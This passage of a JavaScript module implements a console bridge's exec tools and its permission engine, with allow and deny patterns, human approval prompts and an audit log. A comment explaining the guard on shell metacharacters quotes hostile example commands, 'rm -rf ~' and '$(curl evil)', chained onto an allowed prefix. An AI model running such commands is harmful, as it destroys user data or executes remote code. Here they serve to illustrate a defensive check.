// The exec-and-permissions half of the console bridge, extracted from
// connect.mjs so `node --test` can import it without opening a websocket.
// connect.mjs owns the connection, flags and the fs tools; tui.mjs owns
// rendering and input; this module owns everything between: the exec tool
// implementations (shell, tmux, other Claude Code sessions, named agents --
// every child process spawned from an argv array, nothing shell-interpolated
// by the bridge itself), the permission engine with its ask queue, the policy
// file, and the audit JSONL.
//
// Engine boundary, consumed by tui.mjs (keep the three files in sync):
//   engine.caps           -> string[] like ['fs','write','tmux','shell','claude','agent']
//   engine.on(fn)         -> subscribe; events are {t:'activity',rec},
//                            {t:'ask',ask}, {t:'settled',id}, {t:'policy'},
//                            {t:'status',line}
//   engine.status(line)   -> emit a status line through the event stream
//   engine.pending()      -> open asks oldest first: {id,tool,target,label,deadline}
//   engine.decide(id, v)  -> v: 'allow'|'always-allow'|'allow-pattern'|'deny'|'always-deny'
//   engine.policy()       -> {tools:{name:mode}, allow_patterns:[], deny_patterns:[]}
//   engine.modeFor(t, k)  -> effective mode 'ask'|'allow'|'deny' for tool t,
//                            pattern key k; omit k for the tool's base mode
//                            with patterns ignored
//   engine.setMode(t, m)  -> m: 'ask'|'allow'|'deny', persisted
//   engine.dropPattern(list, i) -> remove entry i of 'allow_patterns'|'deny_patterns'
//   engine.toolNames()    -> names of the tools this bridge advertises
//   engine.activity()     -> newest-first in-memory feed of audit records
//   engine.audit(limit)   -> newest-first records from the audit JSONL
//   engine.gate(t, key, label) -> Promise<{allow, why}>; blocks up to 60s on
//                            'ask' (interactive) or denies it at once
//                            (interactive: false); label is what the TUI
//                            shows the human
//   engine.record(rec)    -> append rec to the audit JSONL and the feed
//
// Pattern entries are '<tool>:<prefix>' strings matched on whole words:
// 'sh_run:git status' allows 'git status' and 'git status --short' but not
// 'git statusx'. deny_patterns win over allow_patterns; both win over the
// per-tool mode. A gated call no verdict reaches within the ask window is
// denied, and the tool result says the human did not approve it.
//
// makeEngine({interactive: false}) is daemon mode: every gate resolves from
// policy alone -- allow-mode tools and allow_patterns pass, everything else
// denies immediately, no ask is ever queued. The daemon's OS process is the
// outer permission boundary -- run the bridge as a restricted user/service
// account and the browser user gets exactly that account's reach; the policy
// file narrows further within it.
import fs from 'node:fs';
import path from 'node:path';
import process from 'node:process';
import { spawn } from 'node:child_process';
import { LIMITS, cmdCap } from './bridge-tools.mjs';

export const ASK_MS = 60 * 1000;
export const MODES = ['ask', 'allow', 'deny'];
export const GATED = new Set(['sh_run', 'tmux_list', 'tmux_read', 'tmux_run',
                              'tmux_wait', 'tmux_send', 'agent_run',
                              'claude_list', 'claude_ask', 'codex_list', 'codex_ask']);

export function clampTimeout(v, dflt) {
  const n = Number(v);
  return Number.isFinite(n) && n > 0 ? Math.min(n, 600) : dflt;
}

export function runProc(argv, timeoutS, stdin) {
  return new Promise((resolve) => {
    let out = '', done = false, killed = false;
    let child;
    try {
      child = spawn(argv[0], argv.slice(1),
                    { stdio: [stdin === undefined ? 'ignore' : 'pipe', 'pipe', 'pipe'] });
    } catch (e) {
      resolve({ out: String(e.message || e), code: 127 });
      return;
    }
    if (stdin !== undefined) {
      child.stdin.on('error', () => {});
      child.stdin.end(stdin);
    }
    const cap = (chunk) => {
      if (out.length < LIMITS.MAX_CMD_OUT + 4096) out += chunk;
    };
    child.stdout.on('data', cap);
    child.stderr.on('data', cap);
    const timer = setTimeout(() => { killed = true; child.kill('SIGKILL'); },
                             timeoutS * 1000);
    child.on('error', (e) => {
      if (done) return;
      done = true;
      clearTimeout(timer);
      resolve({ out: String(e.message || e), code: 127 });
    });
    child.on('close', (code) => {
      if (done) return;
      done = true;
      clearTimeout(timer);
      resolve({ out, code: code === null ? 124 : code, killed });
    });
  });
}

// The `pane` wrapper (bin/pane) is the operator's own way of driving panes,
// and when it is on PATH the tmux tools go through it rather than re-typing
// the same tmux incantations here: one implementation of the marker dance,
// and the same failure text a human sees. tmux_send stays raw tmux -- a bare
// key name like C-c is the one thing pane cannot express.
export function findPane(env = process.env) {
  for (const dir of String(env.PATH || '').split(path.delimiter)) {
    if (!dir) continue;
    const p = path.join(dir, 'pane');
    try {
      fs.accessSync(p, fs.constants.X_OK);
      if (fs.statSync(p).isFile()) return p;
    } catch {}
  }
  return '';
}

export function paneLines(v, dflt = 40) {
  return Math.min(Math.max(1, Math.floor(Number(v)) || dflt), 200);
}

export function paneMarker(m) {
  if (typeof m !== 'string' || !m) throw new Error('marker must be a non-empty string');
  try { new RegExp(m); } catch (e) { throw new Error(`marker is not a valid pattern: ${e.message}`); }
  return m;
}

export function paneId(p) {
  if (typeof p !== 'string' || !/^[A-Za-z0-9_.:%@-]+$/.test(p) || p.startsWith('-')) {
    throw new Error(`bad pane id: ${p} -- use an id from tmux_list, like 0:1.2`);
  }
  return p;
}

// Marker semantics copied from the proven bin/pane wrapper, both points load
// bearing there: success/failure is reported via && / || (a literal $? is a
// parse error in fish, which rejects the whole line so the command never
// runs), and the marker is typed as m'_'0 so the echoed command line never
// matches the scan for m_0 -- otherwise the wait would return before the
// command ran.
export function markerTyped(cmd, mark) {
  let c = String(cmd);
  while (/[ \t;]$/.test(c)) c = c.slice(0, -1);
  if (!c) throw new Error('cmd must be a non-empty string');
  return `${c} && echo ${mark}'_'0 || echo ${mark}'_'1`;
}

export function markerScan(text, mark) {
  const m = String(text).match(new RegExp(`${mark}_[01]`, 'g'));
  return m ? (m[m.length - 1].endsWith('0') ? 0 : 1) : null;
}

export function paneTail(text, mark, lines = 20) {
  return String(text).split('\n')
    .filter((l) => l.trim() && (!mark || !l.includes(mark)))
    .slice(-lines).join('\n');
}

// Claude Code runs in the terminal's alternate screen, so a pane holding one
// has NO tmux scrollback (history_size is 0): capture-pane can only ever
// return the visible screen. Everything below is therefore written against
// one screenful -- a reply longer than the pane is tall has genuinely scrolled
// out of reach, and claude_ask says so rather than returning a silent prefix.

// The live input box is the signature, not any single string: a shell pane
// that merely printed "esc to interrupt" (a grep over this very file does)
// would false-positive on markers alone. The box is a rule line, a prompt line
// and a closing rule, always at the bottom of the screen.
const CLAUDE_RULE = /^\s*[\u2500\u2501\u2550]{8,}/;
const CLAUDE_PROMPT_LINE = /^\s*(?:\u276f|>|\u2502\s*>)/;
const CLAUDE_BUSY = /\besc to interrupt\b/;
// A dialog (a permission ask, the trust-this-folder gate) replaces the input
// box, so it needs its own signature. Matching on the question is hopeless --
// the wordings differ per dialog -- so it is the structure that is matched: a
// selected numbered choice plus the confirm footer every dialog carries.
const CLAUDE_CHOICE = /^\s*[\u2502\u2503]?\s*\u276f\s*\d+\.\s/m;
const CLAUDE_FOOT = /(Enter to confirm|esc to cancel|Do you want|Would you like|proceed\?)/i;
const CLAUDE_CHROME = 14;
const CLAUDE_DIALOG_LINES = 30;
const CLAUDE_MAX_PANES = 80;
const CLAUDE_POLL_MS = 1000;
const CLAUDE_PASTE_MS = 300;
const CLAUDE_START_MS = 10000;
const CLAUDE_CALM = 3;
let claudeSeq = 0;

const sleep = (ms) => new Promise((wake) => setTimeout(wake, ms));

async function claudeCapture(target, pane) {
  const r = await runProc(['tmux', 'capture-pane', '-p', '-t', target], 10);
  if (r.code !== 0) throw new Error(r.out.trim() || `no such pane: ${pane}`);
  return r.out;
}

function realLines(text) {
  const all = String(text).split('\n');
  let n = all.length;
  while (n > 0 && !all[n - 1].trim()) n--;
  return all.slice(0, n);
}

export function claudeBoxIndex(lines) {
  for (let i = lines.length - 1; i >= 1 && i >= lines.length - CLAUDE_CHROME; i--) {
    if (CLAUDE_PROMPT_LINE.test(lines[i]) && !/^\s*\u276f\s*\d+\.\s/.test(lines[i])
        && CLAUDE_RULE.test(lines[i - 1] || '')) {
      return i;
    }
  }
  return -1;
}

// 'busy' | 'idle' | 'prompt' for a pane running Claude Code, null for anything
// else. 'prompt' means the session is blocked on its own permission dialog:
// typing at it would answer that dialog, not start a turn.
export function claudeState(text) {
  const real = realLines(text);
  const box = claudeBoxIndex(real);
  if (box < 0) {
    const dialog = real.slice(-CLAUDE_DIALOG_LINES).join('\n');
    return CLAUDE_CHOICE.test(dialog) && CLAUDE_FOOT.test(dialog) ? 'prompt' : null;
  }
  return CLAUDE_BUSY.test(real.slice(-CLAUDE_CHROME).join('\n')) ? 'busy' : 'idle';
}

// Drop the input box and everything under it (closing rule, status line), which
// is the whole of the chrome -- it always sits at the bottom. With no box (a
// permission dialog) the dialog text is the useful part, so nothing is cut.
export function claudeTranscript(text) {
  const lines = realLines(text);
  const box = claudeBoxIndex(lines);
  if (box < 0) return lines;
  // Just above the box sit transient right-aligned hints ('new task? /clear to
  // save 370.9k tokens', '\u25cf high \u00b7 /effort'). Nothing the model writes is
  // indented that far, so the margin is what identifies them, not their words.
  let end = box - 1;
  while (end > 0 && /^ {40,}\S/.test(lines[end - 1])) end--;
  return lines.slice(0, end);
}

function lastLineWith(lines, needle) {
  for (let i = lines.length - 1; i >= 0; i--) {
    if (lines[i].includes(needle)) return i;
  }
  return -1;
}

export const CLAUDE_SCROLLED =
  '(nothing new on screen -- the reply may have scrolled past the top of the pane;'
  + ' make the pane taller or ask for a shorter answer)';

// A submitted turn is echoed into the transcript as '\u276f <first line>' at
// column 0, and nothing the model prints starts that way, so the echo is the
// one anchor worth trusting. Matching the prefix and not just the text matters:
// a short prompt ('continue') also occurs inside the answer.
function echoIndex(lines, prompt, marker = '\u276f') {
  const want = String(prompt || '').split('\n')[0].trim();
  if (!want) return -1;
  for (let i = lines.length - 1; i >= 0; i--) {
    const l = lines[i].trimStart();
    if (!l.startsWith(marker)) continue;
    if (l.slice(1).trimStart().startsWith(want.slice(0, 200))) return i;
  }
  return -1;
}

// What is new on screen between two captures. The prompt echo is the boundary;
// the last line of the before-screen is the fallback for when the echo is not
// findable (Claude Code collapses a long paste to a placeholder), and that
// fallback is only trusted when it leaves something behind -- anchoring on a
// line that is now the last one on screen would silently return nothing.
export function claudeReply(before, after, prompt, transcript = claudeTranscript, marker = '\u276f') {
  const a = transcript(after);
  let start = 0;
  const echo = echoIndex(a, prompt, marker);
  if (echo >= 0) {
    start = echo + 1;
    // A multi-line prompt echoes its remaining lines under the first; they are
    // the question, not the answer.
    for (const line of String(prompt).split('\n').slice(1)) {
      const want = line.trim();
      if (want && (a[start] || '').trim() === want) start++;
    }
  } else {
    const b = transcript(before).filter((l) => l.trim());
    // An unchanged screen means the turn left no trace: say so rather than
    // hand back the previous answer as if it were this one.
    if (b.length && a.filter((l) => l.trim()).join('\n') === b.join('\n')) {
      return CLAUDE_SCROLLED;
    }
    const i2 = b.length ? lastLineWith(a, b[b.length - 1].trim()) : -1;
    if (i2 >= 0) start = i2 + 1;
  }
  return a.slice(start).filter((l) => l.trim()).join('\n') || CLAUDE_SCROLLED;
}

export function claudePanes(rows) {
  const out = [];
  for (const r of rows || []) {
    const state = claudeState(r.text);
    if (state) out.push({ pane: r.id, state, cwd: r.cwd || '', cmd: r.cmd || '' });
  }
  return out;
}

export function claudeListing(found) {
  if (!found.length) return '(no pane on this host is running Claude Code)';
  return found
    .map((f) => `${f.pane}  ${f.state.padEnd(6)}  ${f.cwd}${f.cmd ? `  [${f.cmd}]` : ''}`)
    .join('\n');
}


// Codex's composer uses › and a model/context footer. Require both: command
// names alone miss ssh/bwrap sessions and transcript text alone is ambiguous.
// Braille particles are decoration in the fleet TUI, never input text.
function codexLines(text) {
  return realLines(String(text).replace(/[\u2800-\u28ff]/g, ''));
}
function codexBox(lines) {
  for (let i = lines.length - 1; i >= Math.max(0, lines.length - 8); i--) {
    if (/^\s*›(?!\s*\d+\.)/.test(lines[i])
        && /(?:\bgpt-[\w.-]+\b|\b\d+% context left\b|\? for shortcuts)/.test(lines.slice(i + 1).join('\n'))) return i;
  }
  return -1;
}
const CODEX_PLACEHOLDER = /^(?:Ask Codex to do anything|Explain this codebase|Implement \{feature\}|Find and fix a bug in @filename|Write tests for @filename|Improve documentation in @filename|Summarize recent commits|Run \/review on my current changes)$/;
export function codexState(text) {
  const lines = codexLines(text), tail = lines.slice(-16).join('\n');
  if (/^\s*›\s*\d+\./m.test(tail) && /(?:esc to cancel|enter to (?:confirm|select)|press enter)/i.test(tail)) return 'prompt';
  const box = codexBox(lines);
  if (box < 0) return null;
  if (/esc to interrupt/i.test(tail)) return 'busy';
  const footer = lines.findIndex((line, i) => i > box && /(?:\bgpt-[\w.-]+\b|\b\d+% context left\b|\? for shortcuts)/.test(line));
  if (lines.slice(box + 1, footer).some(line => line.trim())) return 'prompt';
  const input = lines[box].replace(/^\s*›\s*/, '').trim();
  // A blank or recognized placeholder is safe to paste into; anything else
  // belongs to the human, including slash-command menus and pasted drafts.
  return (!input || CODEX_PLACEHOLDER.test(input)) ? 'idle' : 'prompt';
}
export function codexTranscript(text) {
  const lines = codexLines(text), box = codexBox(lines);
  return box < 0 ? lines : lines.slice(0, box);
}
export function codexReply(before, after, prompt) {
  const lines = codexTranscript(after);
  const want = String(prompt || '').replace(/\s+/g, ' ').trim();
  // A terminal wraps long prompts without preserving their source newlines.
  // Consume the echoed question across visual lines before returning a reply.
  for (let i = lines.length - 1; i >= 0; i--) {
    if (!/^\s*›/.test(lines[i])) continue;
    const first = lines[i].replace(/^\s*›\s*/, '').trim();
    if (!first || !want.startsWith(first)) continue;
    let rest = want.slice(first.length).trimStart(), end = i + 1;
    while (rest && end < lines.length) {
      const part = lines[end].trim();
      if (!part || !rest.startsWith(part)) break;
      rest = rest.slice(part.length).trimStart();
      end++;
    }
    if (!rest) return lines.slice(end).filter(line => line.trim()).join('\n') || CLAUDE_SCROLLED;
  }
  return claudeReply(before, after, prompt, codexTranscript, '›');
}
export function codexPanes(rows) {
  return (rows || []).flatMap(r => {
    const state = codexState(r.text);
    return state ? [{pane:r.id, state, cwd:r.cwd || '', cmd:r.cmd || ''}] : [];
  });
}
export function codexListing(found) {
  return found.length ? claudeListing(found) : '(no recognized Codex pane on this host)';
}
const codexAsks = new Set();

export function buildAgents(raw) {
  const agents = {};
  for (const [name, spec] of Object.entries(raw || {})) {
    if (spec && Array.isArray(spec.argv) && spec.argv.length
        && spec.argv.every((a) => typeof a === 'string')) {
      agents[name] = { argv: spec.argv };
    }
  }
  return agents;
}

// {prompt} is replaced as (part of) one argv element and never rebuilt into a
// shell string, so nothing in the prompt can be interpolated.
export function substitutePrompt(argv, prompt) {
  return argv.map((a) => (a === '{prompt}' ? prompt : a));
}

export function patternKey(name, input) {
  switch (name) {
    case 'sh_run': return String(input.cmd || '');
    case 'tmux_run': return String(input.cmd || '');
    case 'tmux_send': return String(input.keys || '');
    case 'tmux_read': return String(input.pane || '');
    case 'tmux_wait': return String(input.pane || '');
    case 'agent_run': return String(input.agent || '');
    // Which session is being driven is the sensitive axis, not the wording of
    // the prompt, so 'always allow' pins a pane the way tmux_read does.
    case 'codex_ask':
    case 'claude_ask': return String(input.pane || '');
    case 'tmux_list': return '';
    case 'codex_list':
    case 'claude_list': return '';
    default: return String(input.path || input.pattern || '');
  }
}

export function describe(name, input) {
  if (name.startsWith('mcp_')) return `${name} ${JSON.stringify(input || {}).slice(0, 160)}`;
  switch (name) {
    case 'sh_run': return `shell: ${input.cmd}`;
    case 'tmux_run': return `pane ${input.pane} -- ${input.cmd}`;
    case 'tmux_send': return `pane ${input.pane} keys: ${input.keys}`;
    case 'tmux_read': return `pane ${input.pane}`;
    case 'tmux_wait': return `pane ${input.pane} wait for /${input.marker}/`;
    case 'tmux_list': return 'list panes';
    case 'codex_list': return 'list Codex panes';
    case 'codex_ask': return `codex in ${input.pane}: ${String(input.prompt || '').slice(0, 60)}`;
    case 'claude_list': return 'list Claude Code panes';
    case 'claude_ask':
      return `claude in ${input.pane}: ${String(input.prompt || '').slice(0, 60)}`;
    case 'agent_run':
      return `agent ${input.agent}: ${String(input.prompt || '').slice(0, 60)}`;
    default: return `${input.path || input.pattern || ''}`;
  }
}

async function paneCall(bin, args, timeoutS) {
  const r = await runProc([bin, ...args], timeoutS);
  const body = cmdCap(r.out).trimEnd() + (r.killed ? '\n(killed on timeout)' : '');
  if (r.code !== 0) throw new Error(body || `pane ${args[0]} failed (exit ${r.code})`);
  return body;
}

function paneTools(bin) {
  return {
    tmux_list: {
      async run() {
        return (await paneCall(bin, ['ls'], 10)) || '(no panes)';
      },
    },
    tmux_read: {
      async run({ pane, lines }) {
        const t = paneId(pane);
        return (await paneCall(bin, ['read', t, String(paneLines(lines))], 10))
          || '(pane is empty)';
      },
    },
    tmux_run: {
      async run({ pane, cmd, timeout_s }) {
        const t = paneId(pane);
        if (typeof cmd !== 'string' || !cmd.trim()) throw new Error('cmd must be a non-empty string');
        const to = clampTimeout(timeout_s, 300);
        return paneCall(bin, ['run', t, cmd, String(to), '40'], to + 15);
      },
    },
    tmux_wait: {
      async run({ pane, marker, timeout_s, lines }) {
        const t = paneId(pane);
        const m = paneMarker(marker);
        const to = clampTimeout(timeout_s, 300);
        return paneCall(bin, ['wait', t, m, String(to), String(paneLines(lines, 20))], to + 15);
      },
    },
  };
}

export function makeExecTools({ shell, tmux, pane, agents, claude, codex }) {
  const tools = {};
  if (shell) {
    tools.sh_run = {
      async run({ cmd, timeout_s }) {
        if (typeof cmd !== 'string' || !cmd) throw new Error('cmd must be a non-empty string');
        const r = await runProc(['/bin/sh', '-c', cmd], clampTimeout(timeout_s, 60));
        const body = cmdCap(r.out)
          + `\n(exit ${r.code}${r.killed ? ', killed on timeout' : ''})`;
        if (r.code !== 0) throw new Error(body);
        return body;
      },
    };
  }
  if (tmux && pane) Object.assign(tools, paneTools(pane));
  if (tmux && !pane) {
    tools.tmux_list = {
      async run() {
        const r = await runProc(['tmux', 'list-panes', '-a', '-F',
          '#{session_name}:#{window_index}.#{pane_index} [#{pane_width}x#{pane_height}] #{pane_current_command} #{pane_title}'], 10);
        if (r.code !== 0) throw new Error(r.out.trim() || 'tmux list-panes failed');
        return r.out.trim() || '(no panes)';
      },
    };
    tools.tmux_read = {
      async run({ pane, lines }) {
        const t = paneId(pane);
        const r = await runProc(['tmux', 'capture-pane', '-p', '-t', t], 10);
        if (r.code !== 0) throw new Error(r.out.trim() || `no such pane: ${pane}`);
        return paneTail(r.out, null, paneLines(lines)) || '(pane is empty)';
      },
    };
    tools.tmux_run = {
      async run({ pane, cmd, timeout_s }) {
        const t = paneId(pane);
        if (typeof cmd !== 'string' || !cmd) throw new Error('cmd must be a non-empty string');
        const mark = `__portal_${process.pid}_${Math.floor(Math.random() * 1e6)}`;
        const typed = markerTyped(cmd, mark);
        const sent = await runProc(['tmux', 'send-keys', '-t', t, typed, 'Enter'], 10);
        if (sent.code !== 0) throw new Error(sent.out.trim() || `no such pane: ${pane}`);
        const deadline = Date.now() + clampTimeout(timeout_s, 300) * 1000;
        for (;;) {
          const cap = await runProc(['tmux', 'capture-pane', '-p', '-t', t], 10);
          const text = cap.code === 0 ? cap.out : '';
          const code = markerScan(text, mark);
          if (code !== null) {
            const body = `${paneTail(text, mark)}\n(exit ${code})`;
            if (code !== 0) throw new Error(body);
            return body;
          }
          if (Date.now() > deadline) {
            throw new Error(`TIMEOUT waiting for the command to finish in ${pane}\n${paneTail(text, mark)}`);
          }
          await new Promise((wake) => setTimeout(wake, 1000));
        }
      },
    };
    tools.tmux_wait = {
      async run({ pane, marker, timeout_s, lines }) {
        const t = paneId(pane);
        const re = new RegExp(paneMarker(marker));
        const n = paneLines(lines, 20);
        const deadline = Date.now() + clampTimeout(timeout_s, 300) * 1000;
        for (;;) {
          const cap = await runProc(['tmux', 'capture-pane', '-p', '-t', t], 10);
          if (cap.code !== 0) throw new Error(cap.out.trim() || `no such pane: ${pane}`);
          if (re.test(cap.out)) return paneTail(cap.out, null, n) || '(pane is empty)';
          if (Date.now() > deadline) {
            throw new Error(`TIMEOUT after waiting for /${marker}/ in ${pane}\n${paneTail(cap.out, null, n)}`);
          }
          await new Promise((wake) => setTimeout(wake, 1000));
        }
      },
    };
  }
  if (tmux) {
    tools.tmux_send = {
      async run({ pane, keys }) {
        const t = paneId(pane);
        if (typeof keys !== 'string' || !keys) throw new Error('keys must be a non-empty string');
        const r = await runProc(['tmux', 'send-keys', '-t', t, '--', keys], 10);
        if (r.code !== 0) throw new Error(r.out.trim() || `no such pane: ${pane}`);
        return `sent to ${pane}`;
      },
    };
  }
  if (claude) {
    tools.claude_list = {
      async run() {
        const r = await runProc(['tmux', 'list-panes', '-a', '-F',
          '#{session_name}:#{window_index}.#{pane_index}\t#{pane_current_command}\t#{pane_current_path}'], 10);
        if (r.code !== 0) throw new Error(r.out.trim() || 'tmux list-panes failed');
        // Every pane is captured and classified by what is on its screen: the
        // process name is useless here, since a session reached over ssh shows
        // as 'ssh' and a sandboxed one as 'bwrap'.
        const all = r.out.trim().split('\n').filter((l) => l);
        const rows = [];
        for (const line of all.slice(0, CLAUDE_MAX_PANES)) {
          const [id, cmd, cwd] = line.split('\t');
          if (!id) continue;
          const cap = await runProc(['tmux', 'capture-pane', '-p', '-t', id], 10);
          rows.push({ id, cmd, cwd, text: cap.code === 0 ? cap.out : '' });
        }
        const listing = claudeListing(claudePanes(rows));
        return all.length > CLAUDE_MAX_PANES
          ? `${listing}\n(only the first ${CLAUDE_MAX_PANES} of ${all.length} panes`
            + ' were examined)'
          : listing;
      },
    };
    tools.claude_ask = {
      async run({ pane, prompt, timeout_s }) {
        const t = paneId(pane);
        if (typeof prompt !== 'string' || !prompt.trim()) {
          throw new Error('prompt must be a non-empty string');
        }
        const before = await claudeCapture(t, pane);
        const state = claudeState(before);
        if (state === null) {
          throw new Error(`${pane} is not running Claude Code (no input box on`
            + ' its screen); claude_list shows the panes that are');
        }
        if (state === 'busy') {
          throw new Error(`${pane} is mid-turn; wait for claude_list to show it`
            + ' idle, or interrupt it with tmux_send C-c');
        }
        if (state === 'prompt') {
          throw new Error(`${pane} is blocked on its own permission dialog;`
            + ' answer that with tmux_send first');
        }
        // Bracketed paste, not send-keys: typed text submits at the first
        // newline, so a multi-line prompt would arrive as several truncated
        // turns. paste-buffer -p hands the TUI the whole prompt as one input,
        // and the Enter that submits it is a separate key.
        const buf = `portal-${process.pid}-${++claudeSeq}`;
        const load = await runProc(['tmux', 'load-buffer', '-b', buf, '-'], 10, prompt);
        if (load.code !== 0) throw new Error(load.out.trim() || 'tmux load-buffer failed');
        const paste = await runProc(['tmux', 'paste-buffer', '-p', '-d', '-b', buf, '-t', t], 10);
        if (paste.code !== 0) throw new Error(paste.out.trim() || `no such pane: ${pane}`);
        await sleep(CLAUDE_PASTE_MS);
        const enter = await runProc(['tmux', 'send-keys', '-t', t, 'Enter'], 10);
        if (enter.code !== 0) throw new Error(enter.out.trim() || `no such pane: ${pane}`);

        const deadline = Date.now() + clampTimeout(timeout_s, 300) * 1000;
        const startBy = Date.now() + CLAUDE_START_MS;
        let seen = before, busy = false, calm = 0;
        for (;;) {
          await sleep(CLAUDE_POLL_MS);
          const cap = await runProc(['tmux', 'capture-pane', '-p', '-t', t], 10);
          if (cap.code === 0) seen = cap.out;
          const st = claudeState(seen);
          if (st === 'prompt') {
            return `${claudeReply(before, seen, prompt)}\n(${pane} is waiting on a`
              + ' permission dialog -- answer it with tmux_send, then read the pane)';
          }
          // A turn stays busy from submit to answer, so a few quiet polls in
          // a row mean it is over. A screen that parses as neither (a redraw, a
          // pager) is not a finished turn and resets that count -- timing out
          // with the tail beats calling a half-drawn screen the answer. Before
          // any turn has started the grace window is what ends the wait: a
          // prompt the TUI swallowed never goes busy at all.
          if (st === 'busy') { busy = true; calm = 0; }
          else if (st === 'idle' && busy) { if (++calm >= CLAUDE_CALM) break; }
          else if (!busy && Date.now() > startBy) break;
          else calm = 0;
          if (Date.now() > deadline) {
            throw new Error(`TIMEOUT waiting for ${pane} to answer; it is still`
              + ` working\n${claudeReply(before, seen, prompt)}`);
          }
        }
        const reply = claudeReply(before, seen, prompt);
        // No turn ran and nothing new is on screen: the text most likely landed
        // somewhere other than a fresh prompt (a slash-command menu, a dialog).
        if (!busy && reply === CLAUDE_SCROLLED) {
          return `${reply}\n(${pane} never showed a turn running -- check it with`
            + ' tmux_read; the prompt may have been taken as a slash command)';
        }
        return reply;
      },
    };
  }
  if (codex) {
    tools.codex_list = {
      async run() {
        const r = await runProc(['tmux', 'list-panes', '-a', '-F',
          '#{session_name}:#{window_index}.#{pane_index}\t#{pane_current_command}\t#{pane_current_path}'], 10);
        if (r.code !== 0) throw new Error(r.out.trim() || 'tmux list-panes failed');
        // Every pane is captured and classified by what is on its screen: the
        // process name is useless here, since a session reached over ssh shows
        // as 'ssh' and a sandboxed one as 'bwrap'.
        const all = r.out.trim().split('\n').filter((l) => l);
        const rows = [];
        for (const line of all.slice(0, CLAUDE_MAX_PANES)) {
          const [id, cmd, cwd] = line.split('\t');
          if (!id) continue;
          const cap = await runProc(['tmux', 'capture-pane', '-p', '-t', id], 10);
          rows.push({ id, cmd, cwd, text: cap.code === 0 ? cap.out : '' });
        }
        const listing = codexListing(codexPanes(rows));
        return all.length > CLAUDE_MAX_PANES
          ? `${listing}\n(only the first ${CLAUDE_MAX_PANES} of ${all.length} panes`
            + ' were examined)'
          : listing;
      },
    };
    tools.codex_ask = {
      async run({ pane, prompt, timeout_s }) {
        const t = paneId(pane);
        if (typeof prompt !== 'string' || !prompt.trim()) {
          throw new Error('prompt must be a non-empty string');
        }
        if (codexAsks.has(t)) throw new Error(`${pane} already has a Codex request in flight`);
        codexAsks.add(t);
        try {
          const before = await claudeCapture(t, pane);
          const state = codexState(before);
          if (state === null) {
            throw new Error(`${pane} is not running Codex (no input box on`
              + ' its screen); codex_list shows the panes that are');
          }
          if (state === 'busy') {
            throw new Error(`${pane} is mid-turn; wait for codex_list to show it`
              + ' idle before asking');
          }
          if (state === 'prompt') {
            throw new Error(`${pane} has a draft or is blocked on its own permission dialog;`
              + ' clear it in the terminal first');
          }
          // Bracketed paste, not send-keys: typed text submits at the first
          // newline, so a multi-line prompt would arrive as several truncated
          // turns. paste-buffer -p hands the TUI the whole prompt as one input,
          // and the Enter that submits it is a separate key.
          const buf = `portal-${process.pid}-${++claudeSeq}`;
          const load = await runProc(['tmux', 'load-buffer', '-b', buf, '-'], 10, prompt);
          if (load.code !== 0) throw new Error(load.out.trim() || 'tmux load-buffer failed');
          const paste = await runProc(['tmux', 'paste-buffer', '-p', '-d', '-b', buf, '-t', t], 10);
          if (paste.code !== 0) throw new Error(paste.out.trim() || `no such pane: ${pane}`);
          await sleep(CLAUDE_PASTE_MS);
          const enter = await runProc(['tmux', 'send-keys', '-t', t, 'Enter'], 10);
          if (enter.code !== 0) throw new Error(enter.out.trim() || `no such pane: ${pane}`);

          const deadline = Date.now() + clampTimeout(timeout_s, 300) * 1000;
          const startBy = Date.now() + CLAUDE_START_MS;
          let seen = before, busy = false, calm = 0;
          for (;;) {
            await sleep(CLAUDE_POLL_MS);
            const cap = await runProc(['tmux', 'capture-pane', '-p', '-t', t], 10);
            if (cap.code !== 0) throw new Error(cap.out.trim() || `${pane} disappeared`);
            seen = cap.out;
            const st = codexState(seen);
            if (st === 'prompt') {
              return `${codexReply(before, seen, prompt)}\n(${pane} is waiting on a`
                + ' dialog or has input pending -- inspect it in the terminal)' ;
            }
            // A turn stays busy from submit to answer, so a few quiet polls in
            // a row mean it is over. A screen that parses as neither (a redraw, a
            // pager) is not a finished turn and resets that count -- timing out
            // with the tail beats calling a half-drawn screen the answer. Before
            // any turn has started the grace window is what ends the wait: a
            // prompt the TUI swallowed never goes busy at all.
            if (st === 'busy') { busy = true; calm = 0; }
            else if (st === 'idle' && busy) { if (++calm >= CLAUDE_CALM) break; }
            else if (!busy && Date.now() > startBy) {
              if (st === 'idle' && codexReply(before, seen, prompt) !== CLAUDE_SCROLLED) break;
              throw new Error(`${pane} did not show a completed Codex turn; inspect the terminal`);
            }
            else calm = 0;
            if (Date.now() > deadline) {
              throw new Error(`TIMEOUT waiting for ${pane} to answer; it is still`
                + ` working\n${codexReply(before, seen, prompt)}`);
            }
          }
          const reply = codexReply(before, seen, prompt);
          // No turn ran and nothing new is on screen: the text most likely landed
          // somewhere other than a fresh prompt (a slash-command menu, a dialog).
          if (!busy && reply === CLAUDE_SCROLLED) {
            return `${reply}\n(${pane} never showed a turn running -- check it with`
              + ' tmux_read; the prompt may have been taken as a slash command)';
          }
          return reply;
        } finally { codexAsks.delete(t); }
      },
    };
  }
  if (agents && Object.keys(agents).length) {
    tools.agent_run = {
      async run({ agent, prompt, timeout_s }) {
        const cfg = agents[agent];
        if (!cfg) {
          throw new Error(`unknown agent: ${agent}; configured: `
            + Object.keys(agents).join(', '));
        }
        if (typeof prompt !== 'string' || !prompt) throw new Error('prompt must be a non-empty string');
        const r = await runProc(substitutePrompt(cfg.argv, prompt),
                                clampTimeout(timeout_s, 300));
        const body = cmdCap(r.out)
          + `\n(exit ${r.code}${r.killed ? ', killed on timeout' : ''})`;
        if (r.code !== 0) throw new Error(body);
        return body;
      },
    };
  }
  return tools;
}

// These tools hand their string to a shell, so a remembered prefix guards the
// command NAME and nothing after it: 'sh_run:git status' as a plain prefix
// also matches 'git status; rm -rf ~' and 'git status $(curl evil)'. The
// characters that turn a remainder into a second command are what disqualify
// the match -- chaining, piping, substitution, redirection, subshells.
export const SHELL_TOOLS = new Set(['sh_run', 'tmux_run']);
export const SHELL_META = /[;&|`$<>(){}\n\r]/;

// `strict` is set for allow lists only. A deny pattern must stay as broad as
// a plain prefix: refusing to match 'git status; rm -rf ~' against a deny
// entry for 'git status' would let the appended command through the very
// list written to stop it.
function patternHit(list, tool, key, strict = false) {
  if (!key) return false;
  const prefix = tool + ':';
  for (const p of list) {
    if (typeof p !== 'string' || !p.startsWith(prefix)) continue;
    const pat = p.slice(prefix.length);
    if (!pat) continue;
    if (key === pat) return true;
    if (!key.startsWith(pat + ' ')) continue;
